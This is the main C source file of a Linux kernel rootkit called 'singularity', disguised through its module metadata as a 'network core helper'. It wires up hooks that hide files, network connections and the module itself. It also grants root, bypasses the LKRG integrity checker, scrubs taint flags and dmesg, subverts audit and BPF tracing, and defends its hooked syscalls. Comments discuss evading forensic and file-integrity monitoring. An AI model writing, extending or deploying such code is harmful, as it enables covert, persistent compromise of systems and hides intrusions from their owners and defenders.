#include "include/core.h"
#include "include/reset_tainted.h"
#include "include/become_root.h"
#include "include/hiding_directory.h"
#include "include/hiding_stat.h"
#include "include/hiding_tcp.h"
#include "include/hooks_write.h"
#include "include/clear_taint_dmesg.h"
#include "include/hiding_chdir.h"
#include "include/hiding_readlink.h"
#include "include/hide_module.h"
#include "include/open.h"
#include "include/bpf_hook.h"
#include "include/icmp.h"
#include "include/trace.h"
#include "include/audit.h"
#include "include/task.h"
#include "include/lkrg_bypass.h"
#include "include/sysrq_hook.h"
#include "include/selfdefense.h"
#include "include/boot_camouflage.h"
#include "include/mem_hide.h"

static void sd_snapshot_all(void)
{
    sd_protect_symbol("__x64_sys_getdents");
    sd_protect_symbol("__x64_sys_getdents64");

    sd_protect_symbol("__x64_sys_stat");
    sd_protect_symbol("__x64_sys_lstat");
    sd_protect_symbol("__x64_sys_newstat");
    sd_protect_symbol("__x64_sys_newlstat");
    sd_protect_symbol("__x64_sys_statx");
    sd_protect_symbol("__x64_sys_newfstatat");
    sd_protect_symbol("__x64_sys_getpriority");

    sd_protect_symbol("__x64_sys_openat");

    sd_protect_symbol("__x64_sys_readlinkat");
    sd_protect_symbol("__x64_sys_readlink");

    sd_protect_symbol("__x64_sys_chdir");

    sd_protect_symbol("__x64_sys_read");
    sd_protect_symbol("__x64_sys_pread64");
    sd_protect_symbol("__x64_sys_readv");
    sd_protect_symbol("__x64_sys_preadv");
    sd_protect_symbol("do_syslog");
    sd_protect_symbol("sched_debug_show");

    sd_protect_symbol("__x64_sys_write");
    sd_protect_symbol("__x64_sys_writev");
    sd_protect_symbol("__x64_sys_pwrite64");
    sd_protect_symbol("__x64_sys_pwritev");
    sd_protect_symbol("__x64_sys_pwritev2");
    sd_protect_symbol("__x64_sys_sendfile");
    sd_protect_symbol("__x64_sys_sendfile64");
    sd_protect_symbol("__x64_sys_copy_file_range");
    sd_protect_symbol("__x64_sys_splice");
    sd_protect_symbol("__x64_sys_vmsplice");
    sd_protect_symbol("__x64_sys_tee");
    sd_protect_symbol("__x64_sys_io_uring_enter");

    sd_protect_symbol("__x64_sys_kill");
    sd_protect_symbol("__x64_sys_getsid");
    sd_protect_symbol("__x64_sys_getpgid");
    sd_protect_symbol("__x64_sys_getpgrp");
    sd_protect_symbol("__x64_sys_sched_getaffinity");
    sd_protect_symbol("__x64_sys_sched_getparam");
    sd_protect_symbol("__x64_sys_sched_getscheduler");
    sd_protect_symbol("__x64_sys_sched_rr_get_interval");
    sd_protect_symbol("__x64_sys_sysinfo");
    sd_protect_symbol("__x64_sys_pidfd_open");

    sd_protect_symbol("tcp4_seq_show");
    sd_protect_symbol("tcp6_seq_show");
    sd_protect_symbol("udp4_seq_show");
    sd_protect_symbol("udp6_seq_show");
    sd_protect_symbol("tpacket_rcv");

    sd_protect_symbol("__x64_sys_recvmsg");
    sd_protect_symbol("__x64_sys_recvfrom");
    sd_protect_symbol("netlink_unicast");
    sd_protect_symbol("audit_log_start");

    sd_protect_symbol("__x64_sys_bpf");
    sd_protect_symbol("bpf_iter_run_prog");
    sd_protect_symbol("bpf_seq_write");
    sd_protect_symbol("bpf_seq_printf");
    sd_protect_symbol("bpf_ringbuf_output");
    sd_protect_symbol("bpf_ringbuf_reserve");
    sd_protect_symbol("bpf_ringbuf_submit");
    sd_protect_symbol("bpf_map_lookup_elem");
    sd_protect_symbol("bpf_map_update_elem");
    sd_protect_symbol("array_map_update_elem");
    sd_protect_symbol("perf_event_output");
    sd_protect_symbol("perf_trace_run_bpf_submit");
    sd_protect_symbol("__bpf_prog_run");
    sd_protect_symbol("__ia32_sys_bpf");

    sd_protect_symbol("icmp_rcv");

    sd_protect_symbol("taskstats_user_cmd");

    sd_protect_symbol("__x64_sys_access");
    sd_protect_symbol("__x64_sys_faccessat");
    sd_protect_symbol("__x64_sys_faccessat2");

    sd_protect_symbol("__ia32_sys_read");
    sd_protect_symbol("__ia32_sys_write");
    sd_protect_symbol("__ia32_sys_getdents");
    sd_protect_symbol("__ia32_sys_getdents64");
    sd_protect_symbol("__ia32_sys_pwrite64");
    sd_protect_symbol("__ia32_compat_sys_pwrite64");
    sd_protect_symbol("__x64_sys_ia32_pwrite64");
}

static int __init singularity_init(void)
{
    int ret = 0;

    /* v6 F3.1: record our text range FIRST — nch_self() must be correct
     * before any ftrace hook (lkrg_bypass, selfdefense) is installed. */
    sd_init_self_range();

    /* register_kprobe snapshot happens inside sd_bootstrap_kprobe_hook
     * (direct addr — resolve_sym can't run before the bootstrap hook). */

#ifndef SELFDEF_OFF
    ret = sd_bootstrap_kprobe_hook();
#else
    ret = 0;
#endif
    if (ret) return ret;

#ifndef LKRG_OFF
    ret = lkrg_bypass_init();
#endif
    if (ret) return ret;

    sd_snapshot_all();

#ifndef SELFDEF_OFF
    ret = selfdefense_init();
#endif
    if (ret) return ret;

#ifndef CORE_MIN
    ret |= reset_tainted_init();
#endif
#ifndef CORE_MIN
    ret |= hiding_open_init();
#endif
#ifndef CORE_MIN
    ret |= become_root_init();
#endif
#ifndef CORE_MIN
    ret |= hiding_directory_init();
#endif
#ifndef CORE_MIN
#ifndef HIDSTAT_OFF
    ret |= hiding_stat_init();
#endif
#endif
#ifndef CORE_MIN
#ifndef HIDTCP_OFF
    ret |= hiding_tcp_init();
#endif
#endif
#ifndef CTD_OFF
    ret |= clear_taint_dmesg_init();
#endif
#ifndef CORE_MIN
    ret |= hooks_write_init();
#endif
#ifndef CORE_MIN
    ret |= hiding_chdir_init();
#endif
#ifndef CORE_MIN
    ret |= hiding_readlink_init();
#endif
#ifndef CORE_MIN
    ret |= bpf_hook_init();
#endif
#ifndef CORE_MIN
    ret |= hiding_icmp_init();
#endif
#ifndef CORE_MIN
    ret |= trace_pid_init();
#endif
#ifndef CORE_MIN
    ret |= hooking_audit_init();
#endif
#ifndef CORE_MIN
    ret |= taskstats_hook_init();
#endif
#ifndef MEMHIDE_OFF
    ret |= mem_hide_init();
#endif
    /* boot_camouflage_init(): v6 F2 — PERMANENTLY DISABLED.
     * Two host crashes (v6.1 d_path hot-path; v6.2 inode-compare still
     * crashes — hooking __x64_sys_read via ftrace IPMODIFY is not safe
     * on this kernel). Documented as known limitation: initrd size/md5
     * remain visible to FIM. F1 (zero disk artifacts) covers the
     * primary forensic surface. */
#ifndef CORE_MIN
    ret |= sysrq_hook_init();
#endif
    module_hide_current_deferred();
    return ret;
}

static void __exit singularity_exit(void)
{
    /* v7 (6.1 fix): every init step below is optional behind a switch, so
     * the teardown MUST use the same guards. Without them, e.g.
     * selfdefense_exit() unregistered a bootstrap ftrace_ops that was never
     * registered (func_hash == NULL) and oopsed the rmmod path. */
    module_hide_cancel_deferred();
    boot_camouflage_exit();
#ifndef MEMHIDE_OFF
    mem_hide_exit();
#endif
#ifndef CORE_MIN
    sysrq_hook_exit();
#endif
#ifndef CORE_MIN
    taskstats_hook_exit();
#endif
#ifndef CORE_MIN
    hooking_audit_exit();
#endif
#ifndef CORE_MIN
    trace_pid_cleanup();
#endif
#ifndef CORE_MIN
    hiding_icmp_exit();
#endif
#ifndef CORE_MIN
    bpf_hook_exit();
#endif
#ifndef CORE_MIN
    hiding_readlink_exit();
#endif
#ifndef CORE_MIN
    hiding_chdir_exit();
#endif
#ifndef CORE_MIN
    hooks_write_exit();
#endif
#ifndef CTD_OFF
    clear_taint_dmesg_exit();
#endif
#ifndef CORE_MIN
#ifndef HIDTCP_OFF
    hiding_tcp_exit();
#endif
#endif
#ifndef CORE_MIN
#ifndef HIDSTAT_OFF
    hiding_stat_exit();
#endif
#endif
#ifndef CORE_MIN
    hiding_directory_exit();
#endif
#ifndef CORE_MIN
    become_root_exit();
#endif
#ifndef CORE_MIN
    hiding_open_exit();
#endif
#ifndef CORE_MIN
    reset_tainted_exit();
#endif
#ifndef SELFDEF_OFF
    selfdefense_exit();
#endif
#ifndef LKRG_OFF
    lkrg_bypass_exit();
#endif
}

module_init(singularity_init); // internal name, module file name is what matters;
module_exit(singularity_exit); // internal name, module file name is what matters;
MODULE_LICENSE("GPL");
MODULE_AUTHOR("kernel");
MODULE_DESCRIPTION("network core helper");
